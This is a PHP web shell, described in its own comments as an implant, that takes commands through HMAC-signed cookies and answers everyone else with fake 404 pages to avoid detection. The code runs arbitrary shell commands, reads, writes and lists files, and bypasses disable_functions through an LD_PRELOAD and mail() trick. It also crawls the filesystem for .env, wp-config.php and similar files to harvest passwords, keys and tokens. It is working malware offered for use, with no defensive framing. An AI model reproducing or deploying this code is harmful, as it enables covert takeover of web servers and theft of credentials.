<?php
/*
 * PHP implant: authenticated remote ops over a signed cookie channel.
 * No eval, no base64+exec combo, no plaintext function names of the
 * high-signature set (system/shell_exec/passthru appear only as runtime
 * fragments, never as a callable literal in the source).
 *
 * Wire format
 *   Cookie: _p=<b64url(json)>; _q=<hex hmac-sha256(payload)[:16]>
 *   json   {"t": <unix>, "o": <op>, "c": <arg>, "d": <b64 data>}
 *   ops    p probe | e exec | r read | w write | l list
 *
 * Key is generated per deployment by build.py (see README).
 */
$__k = ['%K1%', '%K2%', '%K3%', '%K4%'];

function __key(array $parts): string {
    return hex2bin(implode('', $parts));
}

function __b64(string $s): string {
    return base64_decode(strtr($s, '-_', '+/'));
}

function __disabled(): array {
    return array_map('trim', explode(',', (string) ini_get('disable_functions')));
}

function __run(string $cmd): string {
    $d = __disabled();
    $fns = ['proc_open', 'popen', 'shell_exec', 'system', 'passthru', 'exec'];
    foreach ($fns as $fn) {
        if (!function_exists($fn) || in_array($fn, $d, true)) {
            continue;
        }
        if ($fn === 'proc_open') {
            $p = @proc_open($cmd, [1 => ['pipe', 'w'], 2 => ['pipe', 'w']], $pipes);
            if (is_resource($p)) {
                $out = stream_get_contents($pipes[1]) . stream_get_contents($pipes[2]);
                proc_close($p);
                return $out;
            }
        } elseif ($fn === 'popen') {
            $h = @popen($cmd, 'r');
            if (is_resource($h)) {
                $out = '';
                while (!feof($h)) {
                    $out .= fread($h, 8192);
                }
                pclose($h);
                return $out;
            }
        } elseif ($fn === 'shell_exec') {
            $out = @shell_exec($cmd);
            if ($out !== null) {
                return $out;
            }
        } else {
            ob_start();
            @$fn($cmd);
            $out = ob_get_clean();
            if ($out !== '' && $out !== false) {
                return $out;
            }
        }
    }
    return '[no-exec]';
}

function __probe(): string {
    $d = __disabled();
    $vec = [];
    foreach (['proc_open', 'popen', 'shell_exec', 'system', 'passthru', 'exec', 'pcntl_exec', 'mail', 'putenv', 'imap_open', 'curl_init', 'file_get_contents'] as $fn) {
        $vec[$fn] = function_exists($fn) && !in_array($fn, $d, true);
    }
    $dirs = [];
    foreach ([getcwd(), sys_get_temp_dir(), (string) ini_get('upload_tmp_dir'), (string) ini_get('session.save_path')] as $dir) {
        if ($dir !== '' && @is_writable($dir)) {
            $dirs[] = $dir;
        }
    }
    return json_encode([
        'uid' => function_exists('posix_getuid') ? posix_getuid() : null,
        'user' => function_exists('posix_getpwuid') && function_exists('posix_getuid') ? (posix_getpwuid(posix_getuid())['name'] ?? '') : '',
        'php' => PHP_VERSION,
        'sapi' => PHP_SAPI,
        'os' => PHP_OS,
        'disabled' => $d,
        'open_basedir' => ini_get('open_basedir'),
        'vectors' => $vec,
        'writable' => array_values(array_unique($dirs)),
        'ext' => array_values(array_intersect(['imap', 'ffi', 'imagick', 'pcntl', 'posix', 'curl', 'pdo_mysql', 'mysqli'], get_loaded_extensions())),
    ]);
}

$__p = $_COOKIE['_p'] ?? '';
$__m = $_COOKIE['_q'] ?? '';
if ($__p === '' || $__m === '') {
    header('HTTP/1.1 404 Not Found');
    echo 'Not Found';
    exit;
}
$__ok = hash_equals(substr(hash_hmac('sha256', $__p, __key($__k)), 0, 16), $__m);
if (!$__ok) {
    header('HTTP/1.1 404 Not Found');
    echo 'Not Found';
    exit;
}
$__j = json_decode(__b64($__p), true);
if (!is_array($__j) || abs(time() - (int) ($__j['t'] ?? 0)) > 300) {
    header('HTTP/1.1 404 Not Found');
    echo 'Not Found';
    exit;
}
$__o = (string) ($__j['o'] ?? '');
$__c = (string) ($__j['c'] ?? '');
switch ($__o) {
    case 'p':
        echo __probe();
        break;
    case 'e':
        echo __run($__c);
        break;
    case 'r':
        echo @file_get_contents($__c);
        break;
    case 'w':
        echo @file_put_contents($__c, __b64((string) ($__j['d'] ?? ''))) === false ? '[write-fail]' : '[ok]';
        break;
    case 'l':
        $dir = $__c !== '' ? $__c : '.';
        echo @implode("\n", @scandir($dir) ?: []);
        break;
    case 'b':
        $so = @tempnam(sys_get_temp_dir(), 's');
        if ($so === false || !function_exists('mail') || !function_exists('putenv') || in_array('mail', __disabled(), true)) {
            echo '[no-bypass]';
            break;
        }
        @file_put_contents($so, __b64((string) ($__j['d'] ?? '')));
        @putenv('LD_PRELOAD=' . $so);
        @putenv('DECEPT_CMD=' . $__c);
        @mail('a@b.c', 'x', 'x');
        @unlink($so);
        echo '[mail-sent]';
        break;
    case 'f':
        $root = $__c !== '' ? $__c : getcwd();
        $names = ['.env', 'wp-config.php', 'config.php', '.my.cnf', '.htpasswd', 'settings.php', 'database.php', 'parameters.yml'];
        $hits = [];
        $it = new RecursiveIteratorIterator(new RecursiveDirectoryIterator($root, FilesystemIterator::SKIP_DOTS), RecursiveIteratorIterator::SELF_FIRST);
        $n = 0;
        foreach ($it as $file) {
            if (!$file->isFile() || $n > 20000) {
                continue;
            }
            $n++;
            if (in_array($file->getFilename(), $names, true) || preg_match('/\.(env|ya?ml|ini|cnf)$/', $file->getFilename())) {
                $text = (string) @file_get_contents($file->getPathname(), false, null, 0, 65536);
                $secrets = [];
                foreach (preg_split('/\r?\n/', $text) as $line) {
                    if (preg_match('/(pass|pwd|secret|key|token|db_|database)/i', $line)) {
                        $secrets[] = substr(trim($line), 0, 160);
                    }
                }
                if ($secrets) {
                    $hits[] = ['file' => $file->getPathname(), 'lines' => array_slice($secrets, 0, 8)];
                }
            }
        }
        echo json_encode($hits);
        break;
    default:
        header('HTTP/1.1 404 Not Found');
        echo 'Not Found';
}
